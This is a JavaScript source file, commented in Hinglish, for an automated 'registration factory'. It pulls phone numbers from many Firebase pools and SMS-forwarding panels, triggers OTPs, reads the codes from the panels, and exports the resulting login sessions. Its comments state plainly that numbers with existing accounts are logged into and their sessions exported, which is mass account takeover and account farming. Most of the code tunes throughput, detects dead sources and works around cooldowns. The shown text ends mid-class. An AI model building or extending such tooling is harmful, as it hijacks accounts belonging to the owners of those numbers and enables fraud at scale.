// ===== FIREBASE FACTORY — zero se likha gaya registration system ============
//
// ── Purana system kyun phenka ──────────────────────────────────────────────
//   • "already registered = skip" — 90% numbers yahin mar jate the. Par
//     registered number = account MAUJOOD hai, yani usko OTP bhej ke verify
//     karke LOGIN + EXPORT kiya ja sakta hai. Skip karna pure nuksaan tha.
//   • Lane-per-number: har number apna 60s akele bhugatta tha.
//   • Ek hi worker sab kuch karta tha — isliye "abhi sending hai ya receiving"
//     kabhi pata nahi chalta tha.
//
// ── Naya model: 5 independent stage-workers (assembly line) ────────────────
//
//      ┌─────────┐   ┌───────┐   ┌──────────┐   ┌────────┐   ┌────────┐
//      │ PROBE   │──▶│ SEND  │──▶│ RECEIVE  │──▶│ VERIFY │──▶│ EXPORT │
//      │check_mob│   │send_otp│  │batch poll│   │verify  │   │export  │
//      └─────────┘   └───────┘   └──────────┘   └────────┘   └────────┘
//
// Har stage ke apne workers hain aur apna queue. Sab ek saath chalte hain:
// jab 8 numbers OTP bhej rahe hote hain, tab 20 OTP ka intezaar kar rahe hote
// hain, 3 verify ho rahe hain aur 2 export ho rahe hain. Bot panel par ye
// SAB ek saath dikhta hai.
//
// ── Do modes, dono se session milta hai ───────────────────────────────────
//   signup : check_mobile = false → send_otp → verify(is_new:true)  → export
//   login  : check_mobile = true  → send_otp → verify(is_new:false) → export
//
// Login mode hi wo "already registered = skip" ko khatam karta hai.
//
// ── Design rules ──────────────────────────────────────────────────────────
//   1. Koi bhi stage kisi doosre stage ka intezaar nahi karta (shared queue).
//   2. Number ki state ek hi jagah: `activity` map (phone → stage).
//   3. OTP ek batch me padha jata hai (per source), per number nahi.
//   4. Start dabane par chalta rehta hai; khatam na ho to khud refill karta hai.
//   5. I/O injectable — poori factory fake clients se testable hai.

const sleep = (ms) => new Promise((r) => setTimeout(r, Math.max(0, Number(ms) || 0)));
const clamp = (v, lo, hi) => Math.max(lo, Math.min(hi, Number(v) || 0));

// ── Stage names (bot panel inhe seedha dikhata hai) ────────────────────────
export const STAGES = Object.freeze({
  QUEUED: 'queued',
  PROBING: 'probing',
  SENDING: 'sending',
  RECEIVING: 'receiving',
  VERIFYING: 'verifying',
  EXPORTING: 'exporting',
  DONE: 'done',
  FAIL: 'fail',
});

export const STAGE_LABELS = Object.freeze({
  [STAGES.QUEUED]: '📥 queue',
  [STAGES.PROBING]: '🔍 checking',
  [STAGES.SENDING]: '📨 sending otp',
  [STAGES.RECEIVING]: '📬 receiving',
  [STAGES.VERIFYING]: '🔐 verifying',
  [STAGES.EXPORTING]: '📤 exporting',
  [STAGES.DONE]: '✅ done',
  [STAGES.FAIL]: '❌ fail',
});

// ── Adaptive poll interval (panel latency se seekhta hai) ─────────────────
export class PollTuner {
  constructor({ minMs = 400, maxMs = 3_000, startMs = 1_200, minSamples = 5 } = {}) {
    this.minMs = clamp(minMs, 100, 10_000);
    this.maxMs = Math.max(this.minMs, clamp(maxMs, this.minMs, 60_000));
    this.currentMs = clamp(startMs, this.minMs, this.maxMs);
    this.samples = [];
    this.maxSamples = 24;
    this.minSamples = Math.max(1, Number(minSamples) || 5);
  }

  note(latencyMs) {
    const v = Number(latencyMs);
    if (!Number.isFinite(v) || v <= 0) return this.currentMs;
    this.samples.push(v);
    if (this.samples.length > this.maxSamples) this.samples.shift();
    if (this.samples.length < this.minSamples) return this.currentMs;
    const sorted = [...this.samples].sort((a, b) => a - b);
    const p50 = sorted[Math.floor((sorted.length - 1) * 0.5)] || v;
    this.currentMs = clamp(Math.round(p50 / 3), this.minMs, this.maxMs);
    return this.currentMs;
  }

  get ms() {
    return this.currentMs;
  }
}

// ── Stage queue: ek stage ka backlog ──────────────────────────────────────
export class StageQueue {
  constructor(name = '', { capacity = 2_000 } = {}) {
    this.name = name;
    this.capacity = Math.max(1, Number(capacity) || 2_000);
    this.items = [];
  }

  get size() {
    return this.items.length;
  }

  push(item) {
    if (this.items.length >= this.capacity) return false;
    this.items.push(item);
    return true;
  }

  unshift(item) {
    if (this.items.length >= this.capacity) return false;
    this.items.unshift(item);
    return true;
  }

  shift() {
    return this.items.shift() || null;
  }

  clear() {
    this.items = [];
  }
}

// ── Device memory: kaunsa panel SMS forward karta hai ─────────────────────
export class PanelMemory {
  constructor() {
    this.map = new Map(); // deviceId -> { ok, fail, latencies[] }
  }

  _get(id) {
    const key = String(id || '');
    if (!this.map.has(key)) this.map.set(key, { ok: 0, fail: 0, latencies: [] });
    return this.map.get(key);
  }

  noteOk(id, latencyMs = 0) {
    const s = this._get(id);
    s.ok += 1;
    if (Number(latencyMs) > 0) {
      s.latencies.push(Number(latencyMs));
      if (s.latencies.length > 12) s.latencies.shift();
    }
  }

  noteFail(id) {
    this._get(id).fail += 1;
  }

  isDead(id) {
    const s = this._get(id);
    return s.ok === 0 && s.fail >= 3;
  }

  p50(id) {
    const s = this._get(id);
    if (!s.latencies.length) return 0;
    const sorted = [...s.latencies].sort((a, b) => a - b);
    return sorted[Math.floor(sorted.length / 2)];
  }

  trust(id) {
    const s = this._get(id);
    const total = s.ok + s.fail;
    if (!total) return 0.5;
    return s.ok / total;
  }

  snapshot() {
    return [...this.map.entries()].map(([deviceId, s]) => ({
      deviceId,
      ok: s.ok,
      fail: s.fail,
      p50: this.p50(deviceId),
      trust: this.trust(deviceId),
      dead: this.isDead(deviceId),
    })).sort((a, b) => b.ok - a.ok);
  }
}

// ── Number stock: pool se numbers, fair (per-device cap) ──────────────────
export class NumberStock {
  // NOTE: per-device cap *stock* ke liye nahi rakhte. Ek panel (ya legacy
  // pool) me saare numbers ek hi deviceId ke ho sakte hain — cap lagane se
  // pipeline batch-by-batch chalti thi (8 numbers -> khatam -> phir 8).
  // Device fairness sirf `take()` ke order me hai.
  constructor() {
    this.items = [];
    this.seen = new Set();
    this.perDevice = new Map();
  }

  get size() {
    return this.items.length;
  }

  add(entry) {
    const phone = String(entry?.phone || '');
    if (!phone || this.seen.has(phone)) return false;
    const deviceId = String(entry?.deviceId || '');
    this.seen.add(phone);
    this.perDevice.set(deviceId, (this.perDevice.get(deviceId) || 0) + 1);
    this.items.push({ ...entry, phone });
    return true;
  }

  // Dead panel ke numbers stock se hata do. Ye numbers kabhi OTP nahi de
  // sakte, isliye inhe rakhna sirf probe/send slots barbaad karta hai.
  dropDead(predicate) {
    if (typeof predicate !== 'function' || !this.items.length) return 0;
    const before = this.items.length;
    this.items = this.items.filter((entry) => {
      let dead = false;
      try { dead = Boolean(predicate(entry)); } catch { dead = false; }
      if (dead) {
        const deviceId = String(entry?.deviceId || '');
        const n = (this.perDevice.get(deviceId) || 1) - 1;
        if (n <= 0) this.perDevice.delete(deviceId); else this.perDevice.set(deviceId, n);
        this.seen.delete(String(entry?.phone || ''));
        this._setActivity?.(entry?.phone, 'fail', { detail: 'dead panel' });
      }
      return !dead;
    });
    return before - this.items.length;
  }

  take() {
    if (!this.items.length) return null;
    // Sabse kam-use device pehle → ek dead panel poora stock na le
    let bestIdx = 0;
    let bestUse = Infinity;
    for (let i = 0; i < this.items.length; i++) {
      const dev = String(this.items[i]?.deviceId || '');
      const use = this.perDevice.get(dev) || 0;
      if (use < bestUse) {
        bestUse = use;
        bestIdx = i;
      }
    }
    const [item] = this.items.splice(bestIdx, 1);
    const dev = String(item?.deviceId || '');
    const left = (this.perDevice.get(dev) || 1) - 1;
    if (left <= 0) this.perDevice.delete(dev);
    else this.perDevice.set(dev, left);
    return item;
  }

  clear() {
    this.items = [];
    this.seen.clear();
    this.perDevice.clear();
  }
}

// ── Factory ───────────────────────────────────────────────────────────────
// ── DEAD FIREBASE SOURCE DETECTION ───────────────────────────────────────
// Prod me `Firebase 423 … has been deactivated` aa raha tha, aur factory us
// mare hue database se OTP dhoondhti rahi thi: 155 numbers send, 99 timeout,
// 0 session. Ye errors PERMANENT hain — retry se sirf numbers jalte hain.
// 423 = deactivated, 401/403 = permission/expired auth, 402 = quota khatam.
const DEAD_SOURCE_RE = /\b(423|deactivated|has been deactivated|permission[_ ]denied|402|401|403)\b|firebase\s+(423|401|402|403)\b/i;

export function isDeadSourceError(message) {
  const text = String(message || '');
  if (!text) return false;
  if (DEAD_SOURCE_RE.test(text)) return true;
  return /deactivated/i.test(text);
}

// Dead source kitni der ke liye pipeline se bahar rahe. Ye errors manually
// fix hote hain (naya DB URL / naya auth), isliye auto-retry ka koi fayda
// nahi — sirf owner ka action.
const DEAD_SOURCE_QUARANTINE_MS = 30 * 60_000;

export class RegistrationFactory {
  constructor({
    db,
    toingClient,
    logger = console,
    getRuntimeConfig = () => ({}),
    // injected Firebase I/O
    listPoolNumbers = null,
    snapshotSeenOtpState = null,
    waitForOtpCode = null,
    fetchImpl = globalThis.fetch,
    onSession = null,
    shouldAbort = null,
  } = {}) {
    this.db = db;
    this.toingClient = toingClient;
    this.logger = logger;
    this.getRuntimeConfig = getRuntimeConfig;
    this.listPoolNumbers = listPoolNumbers;
    this.snapshotSeenOtpState = snapshotSeenOtpState;
    this.waitForOtpCode = waitForOtpCode;
    this.fetchImpl = fetchImpl;
    this.onSession = onSession;
    this._shouldAbort = shouldAbort;

    this.poller = new PollTuner();
    this.panels = new PanelMemory();
    this.stock = new NumberStock();

    // Stage queues — inhe bot panel bhi padhta hai
    this.queues = {
      probe: new StageQueue('probe'),
      send: new StageQueue('send'),
      receive: new StageQueue('receive'), // tickets awaiting OTP
      verify: new StageQueue('verify'),
      export: new StageQueue('export'),
    };

    this.activity = new Map(); // phone -> { stage, since, mode, detail }
    // Dead sources: sourceKey -> { until, error, at, hits }
    this.deadSources = new Map();
    this.running = false;
    this.stopRequested = false;
    this.startedAt = 0;

    this.stats = {
      poolScans: 0,
      stockAdded: 0,
      probed: 0,
      freshSignup: 0,
      existingLogin: 0,
      probeFails: 0,
      sent: 0,
      sendFails: 0,
      otpReceived: 0,
      otpTimeouts: 0,
      verified: 0,
      verifyFails: 0,
      exported: 0,
      exportFails: 0,
      failedNumbers: 0,
    };

    this.events = [];
    this._workers = [];
    this._lastPoolError = '';
  }

  // ── helpers ──────────────────────────────────────────────────────────────
  _aborted() {
    if (this.stopRequested) return true;
    try { return Boolean(this._shouldAbort && this._shouldAbort()); } catch { return false; }
  }

  _log(level, msg) {
    this.events.push({ ts: Date.now(), level, msg });
    if (this.events.length > 300) this.events.shift();
    const fn = level === 'error' ? 'warn' : 'info';
    try { this.logger?.[fn]?.(`[Factory] ${msg}`); } catch { /* logger optional */ }
  }

  _setActivity(phone, stage, { mode = '', detail = '' } = {}) {
    const prev = this.activity.get(phone);
    this.activity.set(phone, {
      phone,
      stage,
      since: prev?.stage === stage ? prev.since : Date.now(),
      mode: mode || prev?.mode || '',
      detail,
    });
  }

  _drop(phone) {
    this.activity.delete(phone);
  }

  // Kaunsa number kis stage par hai — panel isi ko dikhata hai
  byStage() {
    const out = {
      [STAGES.QUEUED]: [], [STAGES.PROBING]: [], [STAGES.SENDING]: [],
      [STAGES.RECEIVING]: [], [STAGES.VERIFYING]: [], [STAGES.EXPORTING]: [],
    };
    for (const entry of this.activity.values()) {
      if (out[entry.stage]) out[entry.stage].push(entry);
    }
    for (const key of Object.keys(out)) {
      out[key].sort((a, b) => b.since - a.since);
    }
    return out;
  }

  // ── DEAD SOURCE REGISTRY ─────────────────────────────────────────────────
  _sourceKey(source) {
    return String(source?.id ?? source?.url ?? 'default');
  }

  _markSourceDead(source, error) {
    const key = this._sourceKey(source);
    const prev = this.deadSources.get(key);
    const hits = (prev?.hits || 0) + 1;
    const msg = String(error || 'unknown').slice(0, 200);
    this.deadSources.set(key, {
      until: Date.now() + DEAD_SOURCE_QUARANTINE_MS,
      error: msg,
      at: Date.now(),
      hits,
      name: String(source?.name || key),
      url: String(source?.url || ''),
    });
    // DB me bhi record karo taaki yeast aur legacy lanes bhi hatt jayein
    try {
      this.db.recordFirebaseSourceOutcome?.(key, {
        ok: false, error: msg, ms: 0, empty: false,
      });
    } catch { /* db best-effort */ }
    try {
      this.db.db.prepare(
        'UPDATE firebase_sources SET quarantined_until = ?, last_error = ?, fail_streak = fail_streak + 1 WHERE id = ?',
      ).run(Date.now() + DEAD_SOURCE_QUARANTINE_MS, msg, key);
    } catch { /* best-effort */ }

    this._lastPoolError = msg;
    this._log('error', `☠️ DEAD PANEL — ${source?.name || key} hata diya: ${msg.slice(0, 110)}`);
    return this.deadSources.get(key);
  }

  // Dead panel ke saare pending tickets ek saath saaf karo — unka OTP kabhi
  // nahi aayega, isliye budget khatam hone ka intezaar karna sirf time waste.
  _failTicketsOfDeadSource(source, error) {
    const key = this._sourceKey(source);
    const doomed = this.queues.receive.items.filter(
      (t) => this._sourceKey(t.source) === key,
    );
    if (!doomed.length) return 0;
    const doomedSet = new Set(doomed);
    this.queues.receive.items = this.queues.receive.items.filter((t) => !doomedSet.has(t));
    for (const ticket of doomed) {
      this.stats.otpTimeouts += 1;
      this.stats.deadSourceFails = (this.stats.deadSourceFails || 0) + 1;
      try { this.db.releaseClaim(ticket.phone, -1); } catch { /* ignore */ }
      this._setActivity(ticket.phone, STAGES.FAIL, { detail: 'dead panel' });
      this._drop(ticket.phone);
    }
    this._log('warn', `☠️ ${doomed.length} tickets dead panel ${source?.name || key} se hata diye (OTP aa hi nahi sakta)`);
    return doomed.length;
  }

  _isSourceDead(source, now = Date.now()) {
    const rec = this.deadSources.get(this._sourceKey(source));
    if (!rec) return false;
    if (now < rec.until) return true;
    this.deadSources.delete(this._sourceKey(source)); // quarantine khatam
    this._log('info', `♻️ Panel ${rec.name} ka quarantine khatam — dobara try karenge`);
    return false;
  }

  // Sirf zinda sources — dead ones pipeline me nahi ghusne chahiye.
  //
  // ORDER MATTERS: 983 sources me se zyada tar dead hain. Pehle unhi ko
  // try karo jinke paas numbers hain aur auth chal raha hai. `last_ok_at`
  // aur `ok_count` DB se aata hai — jo kabhi chala wo pehle.
  _liveSources(now = Date.now()) {
    let all = [];
    try { all = this.db.listFirebaseRunSources() || []; } catch { all = []; }
    return all
      .filter((src) => !this._isSourceDead(src, now))
      .sort((a, b) => {
        // 1. Sanctioned/quarantined sources sabse peeche (DB level)
        const aQ = Number(a.quarantinedUntil || 0) > now ? 1 : 0;
        const bQ = Number(b.quarantinedUntil || 0) > now ? 1 : 0;
        if (aQ !== bQ) return aQ - bQ;
        // 2. Jo pehle chala (ok_count) wo pehle
        const aOk = Number(a.okCount || 0);
        const bOk = Number(b.okCount || 0);
        if (aOk !== bOk) return bOk - aOk;
        // 3. Recently successful pehle
        return Number(b.lastOkAt || 0) - Number(a.lastOkAt || 0);
      });
  }

  // ── STOCK: pool se numbers bharna (kabhi khatam na ho) ───────────────────
  // ── STOCK: pool se numbers bharna ───────────────────────────────────────
  //
  // ⚠️ PROD KILLER: 983 sources the aur ye loop ek-ek ko SERIAL try karta tha,
  // har ek 20s timeout ke saath. Ek scan = 5+ ghante. Isliye stock hamesha
  // khali rahta tha aur bot "idle" dikhta tha — koi code bug nahi, sirf
  // throughput. Ab saare sources PARALLEL scan hote hain (bounded), aur
  // jitne numbers chahiye utne mil jaate hi loop ruk jata hai.
  async _refillStock({ want = 60 } = {}) {
    if (this.stock.size >= want) return 0;
    const sources = this._liveSources();
    if (!sources.length) {
      const deadCount = this.deadSources.size;
      this._lastPoolError = deadCount
        ? `Saare ${deadCount} Firebase panel dead hain (deactivated / permission denied)`
        : 'Koi Firebase source nahi hai';
      return 0;
    }

    const cfg = this.getRuntimeConfig();
    const parallel = clamp(cfg.factoryPoolScanParallel ?? 32, 1, 128);
    const scanTimeoutMs = clamp(cfg.factoryPoolScanMs ?? 6_000, 2_000, 40_000);
    const now = Date.now();
    const needed = want - this.stock.size;

    let added = 0;
    let scanned = 0;
    let failed = 0;
    let cursor = 0;

    // Bounded parallel scan — jab tak numbers na mil jayein ya sources khatam
    const workers = Array.from({ length: Math.min(parallel, sources.length) }, async () => {
      while (!this._aborted() && added < needed) {
        const idx = cursor++;
        if (idx >= sources.length) return;
        const source = sources[idx];

        let pool = [];
        try {
          pool = await this.listPoolNumbers(source, { timeoutMs: scanTimeoutMs, fetchImpl: this.fetchImpl });
        } catch (err) {
          failed += 1;
          const msg = String(err?.message || err).slice(0, 200);
          this._lastPoolError = msg.slice(0, 120);
          if (isDeadSourceError(msg)) this._markSourceDead(source, msg);
          continue;
        }

        scanned += 1;
        if (!pool?.length) continue;

        for (const entry of pool) {
          if (added >= needed || this._aborted()) break;
          const phone = String(entry?.phone || '');
          if (!phone) continue;
          if (this.activity.has(phone)) continue;
          if (this.db.isPhoneBlocked(phone, now, { ignoreAlreadyRegistered: false })) continue;
          if (this.panels.isDead(entry.deviceId)) continue;
          if (this.stock.add({ ...entry, source })) {
            added += 1;
            this._setActivity(phone, STAGES.QUEUED, { detail: String(source?.name || '') });
          }
        }
      }
    });

    await Promise.all(workers);

    this.stats.poolScans += scanned;
    this.stats.poolScanFails = (this.stats.poolScanFails || 0) + failed;
    this.stats.stockAdded += added;
    if (added > 0) this._lastPoolError = '';
    return added;
  }

  // Stock khali ho to bhi chalti rahe — background refill loop
  async _stockLoop() {
    let emptyScans = 0;
    while (!this._aborted()) {
      const cfg = this.getRuntimeConfig();
      const want = clamp(cfg.factoryStockTarget ?? 80, 5, 5_000);
      let added = 0;
      try {
        if (this.stock.size < want) added = await this._refillStock({ want });
      } catch (err) {
        this._log('error', `stock: ${String(err?.message || err).slice(0, 100)}`);
      }

      // ⚠️ PROD PROBLEM: pool khatam hone par factory chup-chaap "idle" dikhati
      // rahti thi — owner ko pata hi nahi chalta tha ki kyun 0/min hai.
      // Ab exhaustion detect hota hai aur panel exact reason + agla free
      // number ka waqt batata hai.
      const pipelineEmpty = this.stock.size === 0
        && this.queues.send.size === 0
        && this.queues.receive.size === 0
        && this.queues.verify.size === 0;

      if (pipelineEmpty && added === 0) {
        emptyScans += 1;
        if (emptyScans >= 3 && !this.exhausted) {
          this.exhausted = true;
          this.exhaustedAt = Date.now();
          const diag = this._diagnoseExhaustion();
          this._log('warn', `🪫 POOL KHATAM — ${diag.reason} (${diag.blocked} numbers blocked, agla free: ${diag.nextFreeIn})`);
          this._setActivity('__pool__', STAGES.FAIL, { detail: diag.reason });
        } else if (this.exhausted && emptyScans % 15 === 0) {
          // Har ~20s me dobara check (shayad cooldown khatam ho gaya ho)
          const diag = this._diagnoseExhaustion();
          if (diag.free > 0) {
            this.exhausted = false;
            this._log('info', `♻️ Pool wapas zinda — ${diag.free} numbers free ho gaye, scanning dobara`);
          }
        }
        this._exhaustionDiag = this._diagnoseExhaustion();
        // Khali pool par slow poll — bekaar Firebase load nahi.
        // Pehle 3 scan jaldi (exhaustion turant pakde), uske baad 8s.
        await sleep(this.exhausted ? 8_000 : 1_000);
        continue;
      }

      if (added > 0 || this.stock.size > 0) {
        if (this.exhausted) this._log('info', '♻️ Pool refill hua — factory dobara chalu');
        this.exhausted = false;
        emptyScans = 0;
      }
      await sleep(this.stock.size === 0 ? 1_200 : 800);
    }
  }

  // Pool khatam kyun hua — numbers ka hisaab + agla free kab.
  _diagnoseExhaustion() {
    const now = Date.now();
    const out = { blocked: 0, free: 0, nextFreeIn: 'kabhi nahi', reason: 'Pool me naye number nahi mile', sources: 0 };
    try {
      const row = this.db.db.prepare(
        'SELECT COUNT(*) AS total, '
        + 'SUM(CASE WHEN cooldown_until > ? THEN 1 ELSE 0 END) AS cooling '
        + 'FROM used_numbers',
      ).get(now) || {};
      out.blocked = Number(row.cooling || 0);
      const total = Number(row.total || 0);
      out.free = Math.max(0, total - out.blocked);

      const next = this.db.db.prepare(
        'SELECT MIN(cooldown_until) AS nx FROM used_numbers WHERE cooldown_until > ?',
      ).get(now) || {};
      const nx = Number(next.nx || 0);
      if (nx > now) {
        const mins = Math.ceil((nx - now) / 60_000);
        out.nextFreeIn = mins >= 60 ? `${Math.ceil(mins / 60)}h` : `${mins}m`;
      }
    } catch { /* DB best-effort */ }

    try { out.sources = this._liveSources().length; } catch { out.sources = 0; }

    // 🪫 Sabse pehle aur sabse important: dead panels.
    // "0 sessions" ka asli karan aksar yahi hota hai, cooldown nahi.
    if (this.deadSources.size > 0) {
      const first = [...this.deadSources.values()][0];
      const dead = this.deadSources.size;
      out.dead = dead;
      out.deadError = first?.error || '';
      out.deadName = first?.name || '';
      const ageMin = first?.at ? Math.max(1, Math.round((now - first.at) / 60_000)) : 0;
      out.reason = dead === this.deadSources.size && !out.sources
        ? `☠️ Saara ${dead} Firebase panel DEAD hai — "${String(first?.error || '').slice(0, 70)}"`
        : `☠️ ${dead} panel dead hai (${first?.name || ''}), ${out.sources} zinda`;
      if (ageMin) out.reason += ` · ${ageMin}m pehle detect hua`;
      return out;
    }

    if (out.blocked > 0) {
      out.reason = `${out.blocked} numbers cooldown par hain, koi naya nahi mila`;
    } else if (!out.sources) {
      out.reason = 'Koi Firebase source nahi hai';
    } else if (this._lastPoolError) {
      out.reason = `Pool scan fail: ${this._lastPoolError}`;
    }
    return out;
  }

  // ── STAGE 1: PROBE — check_mobile se mode decide ─────────────────────────
  async _probeWorker(workerNo) {
    while (!this._aborted()) {
      // BACKPRESSURE: pehle production me probe workers send queue me
      // "❔ unknown <phone> → send queue" dozens per second daal rahe the
      // jabki FACTORY_SEND_WORKERS=6. Queue phool kar receive backlog bana
      // deta tha. Ab pipeline bhara ho to probe ruk jata hai.
      const cfgP = this.getRuntimeConfig();
      const maxPendingP = clamp(cfgP.factoryMaxPending ?? 60, 1, 2_000);
      const inFlight = this.queues.send.size + this.queues.receive.size + this.queues.verify.size;
      if (inFlight >= maxPendingP) { await sleep(250); continue; }

      // Stock se dead panel ke numbers pehle nikaal do
      if (this.stock.size && this.deadSources.size) {
        this.stock.dropDead((entry) => entry?.source && this._isSourceDead(entry.source));
      }

      const candidate = this.stock.take();
      if (!candidate) {
        // Stock khali — thoda ruk ke phir dekho (stock loop bhar dega)
        await sleep(400);
        continue;
      }
      const phone = candidate.phone;
      this._setActivity(phone, STAGES.PROBING, { detail: String(candidate.deviceId || '') });
      try {
        // 3 tries — check_mobile network blip par number chhodna bewakoofi hai
        let res = null;
        for (let tryNo = 1; tryNo <= 3; tryNo++) {
          res = await this.toingClient.checkMobile(phone, { shouldAbort: () => this._aborted() });
          if (res?.aborted || this._aborted()) break;
          if (res?.ok && typeof res.registered === 'boolean') break;
          if (tryNo < 3) await sleep(400 * tryNo);
        }
        if (res?.aborted || this._aborted()) { this._drop(phone); continue; }
        this.stats.probed += 1;

        // ⚠️ YHAN WO BUG THA: registered === true par skip karna.
        // Ab dono case aage badhte hain — bas mode alag hota hai.
        //
        // `check_mobile` ka uncertain result (network/timeout/5xx) FAIL nahi
        // hai. Production logs me har number "❔ unknown" aa raha tha — matlab
        // har probe fail ho raha tha aur otp_timeout hota tha. Ab 3 tries,
        // aur phir bhi uncertain ho to bhi send_otp try hota hai (mode unknown
        // = pehle signup, verify fail par login retry).
        let mode = 'signup';
        if (res?.ok && res.registered === true) mode = 'login';
        else if (!res?.ok || res.registered !== false) {
          mode = 'unknown';
          this.stats.probeUncertain = (this.stats.probeUncertain || 0) + 1;
        }

        if (mode === 'login') this.stats.existingLogin += 1;
        else if (mode === 'signup') this.stats.freshSignup += 1;
        else if (mode === 'unknown') {
          // check_mobile ka jawab nahi mila — phir bhi aage badho
          this.stats.freshSignup += 0;
        }

        this.queues.send.push({ ...candidate, mode, toingKey: res?.key || '' });
        this._setActivity(phone, STAGES.QUEUED, { mode, detail: mode });
        this._log('info', `${mode === 'login' ? '🔑 existing' : mode === 'signup' ? '🆕 fresh' : '❔ unknown'} ${phone} → send queue`);
      } catch (err) {
        this.stats.probeFails += 1;
        this._log('error', `probe ${phone}: ${String(err?.message || err).slice(0, 90)}`);
        this._drop(phone);
      }
    }
  }

  // ── STAGE 2: SEND — send_otp, phir number chhod do ──────────────────────
  async _sendWorker(workerNo) {
    const cfg = this.getRuntimeConfig();
    while (!this._aborted()) {
      const maxPending = clamp(cfg.factoryMaxPending ?? 60, 1, 2_000);
      if (this.queues.receive.size >= maxPending) { await sleep(200); continue; }

      // ⚠️ PROD: dead panel ke numbers send karna = OTP kabhi nahi aayega =
      // number jal jaye 10 min ke cooldown me. Isliye send se PEHLE check.
      if (this.queues.send.items.length) {
        const doomedSource = this.queues.send.items.find(
          (it) => it.source && this._isSourceDead(it.source),
        );
        if (doomedSource) {
          const before = this.queues.send.items.length;
          this.queues.send.items = this.queues.send.items.filter(
            (it) => !(it.source && this._isSourceDead(it.source)),
          );
          const dropped = before - this.queues.send.items.length;
          for (const it of this.queues.send.items.length ? [] : []) { /* noop */ }
          if (dropped > 0) {
            this.stats.deadSourceFails = (this.stats.deadSourceFails || 0) + dropped;
            this._log('warn', `☠️ ${dropped} numbers send nahi kiye — panel dead hai (number bach gaya)`);
            await sleep(500);
            continue;
          }
        }
      }

      const item = this.queues.send.shift();
      if (!item) { await sleep(150); continue; }
      const phone = item.phone;
      this._setActivity(phone, STAGES.SENDING, { mode: item.mode });
      const laneId = -Math.abs(Number(workerNo) || 1);

      const lock = this.db.tryClaimPhone(phone, laneId, {
        ttlMs: cfg.claimLockTtlMs || 120_000,
        ignoreAlreadyRegistered: false,
      });
      if (!lock.ok) { this._drop(phone); continue; }

      try {
        const watermark = await this._safeWatermark(item);
        const sendRes = await this.toingClient.sendOtp(phone, {
          shouldAbort: () => this._aborted(),
          preferredKey: item.toingKey || '',
        });
        if (sendRes?.aborted || this._aborted()) { this.db.releaseClaim(phone, laneId); this._drop(phone); continue; }
        this.stats.sent += 1;

        if (!sendRes?.ok) {
          this.stats.sendFails += 1;
          const reason = String(sendRes?.reason || 'send_otp failed');
          // "already registered" ab SKIP nahi — matlab mode login tha aur
          // server ne is_new nahi maana. Aage verify is_new:false se hoga.
          const isAlready = Boolean(sendRes?.alreadyRegistered) || /already\s*registered/i.test(reason);
          if (isAlready) {
            this.queues.send.unshift({ ...item, mode: 'login' });
            this._setActivity(phone, STAGES.QUEUED, { mode: 'login', detail: 'retry as login' });
            await sleep(300);
            this.db.releaseClaim(phone, laneId);
            continue;
          }
          if (sendRes?.suspended) {
            this.db.markNumberUsed(phone, { status: 'suspended', slotId: laneId, source: 'factory_send' });
            this.stats.failedNumbers += 1;
            this._setActivity(phone, STAGES.FAIL, { detail: 'suspended' });
            this._drop(phone);
            continue;
          }
          const coolMs = Number(sendRes?.retryCooldownMs) || 0;
          if (coolMs > 0) {
            this.db.markNumberUsed(phone, { status: 'send_otp_blocked', slotId: laneId, cooldownMs: coolMs, source: 'factory_send' });
            this.stats.failedNumbers += 1;
            this._setActivity(phone, STAGES.FAIL, { detail: 'blocked' });
            this._drop(phone);
            continue;
          }
          this.db.releaseClaim(phone, laneId);
          this.stats.failedNumbers += 1;
          this._setActivity(phone, STAGES.FAIL, { detail: reason.slice(0, 40) });
          this._drop(phone);
          continue;
        }

        // OTP chala gaya — number ab RECEIVE stage ka. Ticket banao.
        const ticket = {
          phone,
          mode: item.mode,
          deviceId: String(item.deviceId || ''),
          source: item.source,
          sid: sendRes.sid || '',
          tid: sendRes.tid || '',
          key: sendRes.key || item.toingKey || '',
          sendDeviceId: sendRes.deviceId || '',
          watermark,
          sentAt: Date.now(),
          // Deadline pehle POLL par set hota hai (neeche _pollGroup me).
          // Pehle enqueue ke waqt set hota tha — queue me 60 tickets pade rehne
          // par 45s baad sab dead ho jate the bina ek poll ke.
          deadline: 0,
          enqueuedAt: Date.now(),
          polls: 0,
          rejectedCodes: new Set(),
        };
        this.queues.receive.push(ticket);
        this._setActivity(phone, STAGES.RECEIVING, { mode: item.mode, detail: String(item.deviceId || '') });
        this._log('info', `📨 sent ${phone} (${ticket.mode}) → receive queue (${this.queues.receive.size})`);
      } catch (err) {
        this.stats.sendFails += 1;
        this.db.releaseClaim(phone, laneId);
        this._log('error', `send ${phone}: ${String(err?.message || err).slice(0, 90)}`);
        this._drop(phone);
      }
    }
  }

  async _safeWatermark(item) {
    try {
      const deviceIds = item?.deviceId ? [item.deviceId] : [];
      return await this.snapshotSeenOtpState(item.source, item.phone, { deviceIds, fetchImpl: this.fetchImpl });
    } catch {
      return null;
    }
  }

  // ── STAGE 3: RECEIVE — ek batch poll me SAARE tickets ───────────────────
  async _receiveWorker(workerNo) {
    const cfg = this.getRuntimeConfig();
    while (!this._aborted()) {
      const now = Date.now();
      const all = this.queues.receive.items;
      if (!all.length) { await sleep(200); continue; }

      // Timeout waale nikaal do
      const alive = [];
      const hardCapMs = clamp(cfg.factoryQueueHardCapMs ?? 300_000, 30_000, 900_000);
      for (const t of all) {
        // Deadline sirf tab lagu jab ticket ka pehla poll ho chuka ho.
        // Queue me intezaar karna timeout nahi hai — warna backlog khud ko
        // maar deta hai. Sirf ek badi hard cap (5 min) rakhi hai.
        const started = t.deadline > 0;
        const expired = started ? now >= t.deadline : now - (t.enqueuedAt || now) >= hardCapMs;
        if (expired) this._onTimeout(t);
        else alive.push(t);
      }
      this.queues.receive.items = alive;
      if (!alive.length) continue;

      // Source ke hisaab se group — ek source = ek inbox poll
      const groups = new Map();
      for (const t of alive) {
        const key = String(t.source?.id ?? t.source?.url ?? 'default');
        if (!groups.has(key)) groups.set(key, { source: t.source, tickets: [] });
        groups.get(key).tickets.push(t);
      }

      // Multi-source: groups ko parallel chalao (ek slow panel doosre ko na roke)
      const groupList = [...groups.values()];
      await Promise.all(groupList.map(async ({ source, tickets }) => {
        if (this._aborted()) return;
        try {
          await this._pollGroup(source, tickets);
        } catch (err) {
          this._log('error', `receive: ${String(err?.message || err).slice(0, 90)}`);
        }
      }));
      // Tick ka intezaar — panel latency se seekha hua
      if (Date.now() < (this._nextPollAt || 0)) await sleep(Math.min(800, this._nextPollAt - Date.now()));
      this._nextPollAt = Date.now() + this.poller.ms;
    }
  }

